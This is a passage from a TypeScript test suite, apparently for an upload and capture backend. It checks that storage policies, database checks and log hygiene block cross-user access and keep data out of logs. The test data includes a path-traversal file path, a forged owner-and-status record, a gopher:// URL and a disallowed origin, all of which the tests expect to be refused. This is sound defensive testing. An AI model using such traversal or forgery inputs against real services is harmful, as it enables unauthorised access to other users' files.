    expect(direct.error?.code).toBe("23505");
  });

  // The database check and the storage policies are the last line. These
  // tests remove the endpoint's own care (a context that claims to be B while
  // holding A's session, as a bug in the path builder would) and show that the
  // backstops still refuse.
  it("is stopped by the storage policy even if the endpoint built a path in another user's folder", async () => {
    const before = await snapshot(b);
    const confused = sessionContext(b.id, a.client);
    await expect(reserveUpload(confused, { contentType: "image/png", size: 10 })).rejects.toBeInstanceOf(CaptureBackendError);
    // B's file is invisible to A's session, so it cannot be confirmed either.
    expect(await captureItem(confused, { kind: "image", id: b.imageItemId, contentType: "image/png" })).toEqual({ outcome: "upload_missing" });
    expect(await snapshot(b)).toBe(before);
    expect(await filesOf(b)).toEqual([b.filePath]);
  });

  it("is stopped by the database check even if the endpoint tried to attach another user's file", async () => {
    const before = await snapshot(b);
    const mine = sessionContext(a.id, a.client);
    const id = randomUUID();
    for (const file_path of [b.filePath, `${a.id}/../${b.filePath}`, `/${b.filePath}`, `${b.id}/${id}.png`]) {
      await expect(mine.insertItem({ id, kind: "image", file_path, skip_ai: false })).rejects.toBeInstanceOf(CaptureBackendError);
    }
    // And the insert trigger, the grants and row-level security keep the owner and status out of reach.
    const forged = { id, kind: "note", user_note: "x", skip_ai: false, user_id: b.id, status: "ready" } as never;
    await expect(mine.insertItem(forged)).rejects.toBeInstanceOf(CaptureBackendError);
    expect(await added(a)).toEqual([]);
    expect(await snapshot(b)).toBe(before);

    // Positive case: the same call with A's own path is accepted.
    expect(await mine.insertItem({ id, kind: "image", file_path: `${a.id}/${id}.png`, skip_ai: false })).toEqual({ outcome: "created", skipAi: false });
  });
});

describe("logs", () => {
  it("carry identifiers and outcomes, and never the link, the note or the user", async () => {
    const id = randomUUID();
    const replies = [
      await capture(a, { kind: "link", url: `https://example.com/${SENTINEL}?key=${SENTINEL}`, note: `${SENTINEL} note`, id }),
      await capture(a, { kind: "link", url: `https://example.com/${SENTINEL}`, id }),
      await capture(a, { kind: "note", note: `${SENTINEL} only` }),
      await capture(a, { kind: "note", note: `${SENTINEL}\u0000` }),
      await capture(a, { kind: "link", url: `gopher://${SENTINEL}.example/` }),
      await capture(a, { kind: "note", note: "x", [SENTINEL]: SENTINEL }),
      await capture(a, { kind: "note", note: SENTINEL }, { headers: { origin: `https://${SENTINEL}.example` } }),
      await capture(a, null, { raw: `{"note":"${SENTINEL}"` }),
      await capture(b, { kind: "note", note: `${SENTINEL} conflict`, id }),
    ];
    expect(replies.map((response) => response.status)).toEqual([201, 200, 201, 400, 400, 400, 403, 400, 409]);
    for (const response of replies) expect(await response.text()).not.toContain(SENTINEL);

    const captureLines = logLines.filter((line) => line.includes('"source":"capture"'));
    expect(captureLines).toHaveLength(9);
    for (const line of logLines) {
      expect(line).not.toContain(SENTINEL);
      expect(line).not.toContain(a.id);
      expect(line).not.toContain(b.id);
    }
    expect(JSON.parse(captureLines[0])).toEqual({ source: "capture", event: "capture", itemId: id, kind: "link", auth: "session", outcome: "created", ms: expect.any(Number) });
    expect(captureLines.map((line) => JSON.parse(line).outcome)).toEqual([
      "created", "duplicate", "created", "invalid_note", "unsupported_url_scheme", "unknown_field", "forbidden_origin", "invalid_json", "conflict",
    ]);
  });
});
